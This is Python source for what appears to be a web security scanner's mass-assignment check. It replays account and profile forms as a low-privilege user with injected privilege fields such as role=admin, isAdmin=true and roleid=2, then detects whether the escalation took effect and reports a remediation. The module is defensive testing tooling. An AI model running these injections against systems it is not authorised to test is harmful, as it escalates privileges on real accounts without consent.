"""
Mass-assignment (a.k.a. autobinding / object-injection) technique.

Profile / account / register forms often bind every submitted field straight
onto the backing user record. If the server trusts the request body, a
low-privilege user can smuggle in a field the UI never exposes — `role=admin`,
`isAdmin=true`, `roleid=2` — and silently escalate their own privileges.

Strategy (mutating ONLY the authenticated USER identity):
  1. Find profile/account/update/register style POST forms (action or endpoint
     URL contains profile|account|update|settings|register|email|user).
  2. For each candidate, replay the form's *normal* fields (current values,
     email kept verbatim) PLUS a single injected privilege field at a time.
  3. Re-fetch the account/profile view as USER and decide — via success_marker,
     via differential against the ADMIN view, or via a privilege signal that
     newly appeared after the write — whether the injected field stuck.

We inject one field per request and re-baseline before each attempt, so the
field that actually *causes* the change is the one we attribute the finding to
(a field that no-ops leaves before==after and is not flagged).
"""
from __future__ import annotations

import re
from typing import Iterable, Optional
from urllib.parse import urljoin, urlsplit

from bs4 import BeautifulSoup

from ..core.base import ScanContext, Technique
from ..core.differential import Verdict
from ..core.models import Confidence, Finding, HttpExchange, Role, Severity


# Forms/endpoints worth probing — their action/URL mentions one of these.
_TARGET_HINTS = ("profile", "account", "update", "settings", "register", "email", "user")

# Privilege fields we try to smuggle in, one per request. (name, value, kind)
# `kind` drives how strongly a reflected value counts as proof.
_INJECTIONS: list[tuple[str, str, str]] = [
    ("roleid", "2", "id"),
    ("role", "admin", "role"),
    ("isAdmin", "true", "flag"),
    ("admin", "true", "flag"),
    ("is_admin", "true", "flag"),
    ("account_type", "admin", "role"),
]

# Generic "I can now see admin functionality" markers (weak — TENTATIVE only).
_ADMIN_FUNC_MARKERS = (
    "admin panel", "administrator", "admin interface", "manage users",
    "delete user", "user administration", "/admin",
)

# Candidate account/profile view paths to crawl for forms if discovery is thin.
_VIEW_PATHS = ("/my-account", "/account", "/profile", "/settings", "/user", "/me")

_MAX_TARGETS = 8           # keep the mutation budget bounded
_REMEDIATION = (
    "Bind request bodies to an explicit allow-list of user-editable fields "
    "(DTO / form object). Never autobind privilege attributes (role, isAdmin, "
    "account_type, group) from client input; set those server-side only."
)


class MassAssignmentTechnique(Technique):
    """Inject privilege fields into profile/account update forms as a USER."""

    name = "mass-assignment"
    description = (
        "Replays profile/account/register forms as the low-priv USER with extra "
        "privilege fields (role=admin, isAdmin=true, roleid=2, ...) and checks "
        "whether the elevated attribute stuck."
    )
    category = "access-control"

    # ------------------------------------------------------------------ run
    def run(self, ctx: ScanContext) -> Iterable[Finding]:
        if not ctx.sessions.is_authenticated(Role.USER):
            return  # nothing to mutate safely — never touch an unknown identity
        user = ctx.sessions.client_for(Role.USER)
        if user is None:
            return
        admin = ctx.sessions.client_for(Role.ADMIN) \
            if ctx.sessions.is_authenticated(Role.ADMIN) else None

        seen_findings: set[str] = set()
        for target in self._collect_targets(ctx, user)[:_MAX_TARGETS]:
            try:
                yield from self._probe(ctx, user, admin, target, seen_findings)
            except Exception:  # noqa: BLE001 — best-effort, never raise out of run()
                continue

    # -------------------------------------------------------- target gather
    def _collect_targets(self, ctx: ScanContext, user) -> list[dict]:
        """Build a deduped list of {post_url, fields, view_url} candidates."""
        targets: list[dict] = []
        seen: set[str] = set()

        def add(post_url: str, fields: dict[str, str], view_url: str) -> None:
            key = post_url + "|" + ",".join(sorted(fields))
            if key in seen:
                return
            seen.add(key)
            targets.append({"post_url": post_url, "fields": dict(fields), "view_url": view_url})

        # 1) Endpoints already discovered by the crawler.
        for ep in ctx.endpoints:
            if (ep.method or "").upper() != "POST":
                continue
            if not self._is_target(ep.url):
                continue
            add(ep.url, dict(ep.params or {}), ep.url)

        # 2) Parse forms directly off likely account/profile pages (gives us the
        #    real current field values, including the email to keep verbatim).
        pages = {urljoin(ctx.base_url + "/", p.lstrip("/")) for p in _VIEW_PATHS}
        for ep in ctx.endpoints:  # also revisit GET pages that look accounty
            if (ep.method or "GET").upper() == "GET" and self._is_target(ep.url):
                pages.add(ep.url)
        for page_url in pages:
            ex = self._safe_get(user, page_url)
            if ex is None or ex.error or ex.status >= 400 or not ex.body:
                continue
            for action, fields in self._forms_in(ex):
                if self._is_target(action):
                    add(action, fields, ex.url)
        return targets

    # --------------------------------------------------------------- probing
    def _probe(self, ctx: ScanContext, user, admin, target: dict,
               seen: set[str]) -> Iterable[Finding]:
        post_url = target["post_url"]
        view_url = target["view_url"]
        normal = target["fields"]

        # Privileged ground-truth view (optional corroboration via ctx.diff()).
        admin_view = self._safe_get(admin, view_url) if admin else None

        for fname, fval, kind in _INJECTIONS:
            # Re-baseline before EACH attempt so we attribute the change to the
            # specific field that caused it (and skip no-op duplicates).
            before = self._safe_get(user, view_url)
            before_body = (before.body if before else "") or ""

            payload = dict(normal)
            payload[fname] = fval  # the smuggled privilege field
            post_ex = self._safe_post(user, post_url, payload, fname, fval)
            if post_ex is None:
                continue

            after = self._safe_get(user, view_url)
            after_body = (after.body if after else "") or ""
            corpus = (after_body + "\n" + (post_ex.body or ""))

            verdict = self._evaluate(
                ctx, fname, fval, kind, before_body, corpus, after, admin_view
            )
            if verdict is None:
                continue
            confidence, reason = verdict

            dk = f"{urlsplit(post_url).path}|{fname}"
            if dk in seen:
                continue
            seen.add(dk)

            evidence = [e for e in (before, post_ex, after, admin_view) if e is not None]
            yield Finding(
                title=f"Mass assignment of privilege field '{fname}' on {urlsplit(post_url).path}",
                technique=self.name,
                severity=Severity.HIGH,
                confidence=confidence,
                url=post_url,
                detail=(
                    f"As the low-privilege USER, submitting the account/profile form "
                    f"with an extra field `{fname}={fval}` was accepted and the "
                    f"privileged attribute stuck. {reason}"
                ),
                remediation=_REMEDIATION,
                evidence=evidence,
                extra={
                    "injected_field": fname,
                    "injected_value": fval,
                    "post_url": post_url,
                    "view_url": view_url,
                    "normal_fields": sorted(normal.keys()),
                },
            )

    # ------------------------------------------------------------ evaluation
    def _evaluate(
        self,
        ctx: ScanContext,
        fname: str,
        fval: str,
        kind: str,
        before_body: str,
        after_corpus: str,
        after_ex: Optional[HttpExchange],
        admin_view: Optional[HttpExchange],
    ) -> Optional[tuple[Confidence, str]]:
        """Decide if the injected field stuck. Returns (confidence, reason) or None."""
        before_l = before_body.lower()
        after_l = after_corpus.lower()

        # (a) Strongest oracle: a configured success marker that appeared only
        #     after the write. CERTAIN.
        for m in ctx.success_markers or []:
            ml = m.lower()
            if ml and ml in after_l and ml not in before_l:
                return (Confidence.CERTAIN,
                        f"Privileged success marker {m!r} appeared in the USER view "
                        f"only after the injection.")

        # (b) Differential corroboration against the ADMIN view of the same page.
        #     compare() also honours success_markers internally.
        if admin_view is not None and after_ex is not None:
            diff = ctx.diff(admin_view, after_ex)
            if diff.verdict == Verdict.MISSING_AC and diff.confidence >= Confidence.FIRM:
                # Only trust it if something privileged is *new* post-write.
                if self._new_signals(fname, fval, kind, before_l, after_l):
                    return (diff.confidence,
                            f"After the write the USER view matches the ADMIN view "
                            f"({diff.reason}).")

        # (c) Reflection / state change: a privilege signal tied to this field
        #     newly appears in the response or refreshed page.
        sig = self._new_signals(fname, fval, kind, before_l, after_l)
        if sig:
            strong = kind in ("role", "flag")
            conf = Confidence.FIRM if strong else Confidence.TENTATIVE
            return (conf,
                    f"Privilege signal {sig!r} was absent before the write and "
                    f"present afterwards — the field appears to have bound to the "
                    f"user record. Verify the account is genuinely elevated.")
        return None

    def _new_signals(self, fname: str, fval: str, kind: str,
                     before_l: str, after_l: str) -> Optional[str]:
        """Return the first privilege indicator that is new (after & not before)."""
        candidates: list[str] = []
        if kind == "role":                       # role / account_type = admin
            candidates += ["administrator", "admin"]
        elif kind == "flag":                     # isAdmin / admin / is_admin = true
            candidates += [
                f'"{fname.lower()}":true', f"{fname.lower()}=true",
                f'"{fname.lower()}": true', f"{fname.lower()} true",
            ]
        elif kind == "id":                        # roleid = 2 — weak on its own
            candidates += [f'"{fname.lower()}":{fval}', f"{fname.lower()}={fval}"]
        # Generic admin-functionality unlock is corroborating for any field.
        candidates += list(_ADMIN_FUNC_MARKERS)

        for c in candidates:
            if c and c in after_l and c not in before_l:
                return c
        return None

    # --------------------------------------------------------------- helpers
    @staticmethod
    def _is_target(url: Optional[str]) -> bool:
        if not url:
            return False
        path = urlsplit(url).path.lower()
        return any(h in path for h in _TARGET_HINTS)

    @staticmethod
    def _forms_in(ex: HttpExchange) -> list[tuple[str, dict[str, str]]]:
        """Extract (absolute_action, current_field_values) for each POST form."""
        out: list[tuple[str, dict[str, str]]] = []
        try:
            soup = BeautifulSoup(ex.body, "html.parser")
        except Exception:  # noqa: BLE001
            return out
        for form in soup.find_all("form"):
            method = (form.get("method") or "POST").upper()
            if method != "POST":
                continue
            action = urljoin(ex.url, form.get("action") or ex.url)
            fields: dict[str, str] = {}
            for inp in form.find_all("input"):
                name = inp.get("name")
                if not name:
                    continue
                itype = (inp.get("type") or "text").lower()
                if itype in ("submit", "button", "reset", "image", "file", "password"):
                    continue
                if itype in ("checkbox", "radio") and not inp.has_attr("checked"):
                    continue
                fields[name] = inp.get("value", "") or ""
            for ta in form.find_all("textarea"):
                if ta.get("name"):
                    fields[ta.get("name")] = ta.text or ""
            for sel in form.find_all("select"):
                name = sel.get("name")
                if not name:
                    continue
                opt = sel.find("option", selected=True) or sel.find("option")
                fields[name] = (opt.get("value", opt.text) if opt else "") or ""
            out.append((action, fields))
        return out

    @staticmethod
    def _safe_get(client, url: str) -> Optional[HttpExchange]:
        if client is None or not url:
            return None
        try:
            return client.get(url, allow_redirects=True, role=None)
        except Exception:  # noqa: BLE001
            return None

    @staticmethod
    def _safe_post(client, url: str, data: dict[str, str],
                   fname: str, fval: str) -> Optional[HttpExchange]:
        try:
            return client.post(url, data=data, allow_redirects=True, role=Role.USER.value)
        except Exception:  # noqa: BLE001
            return None
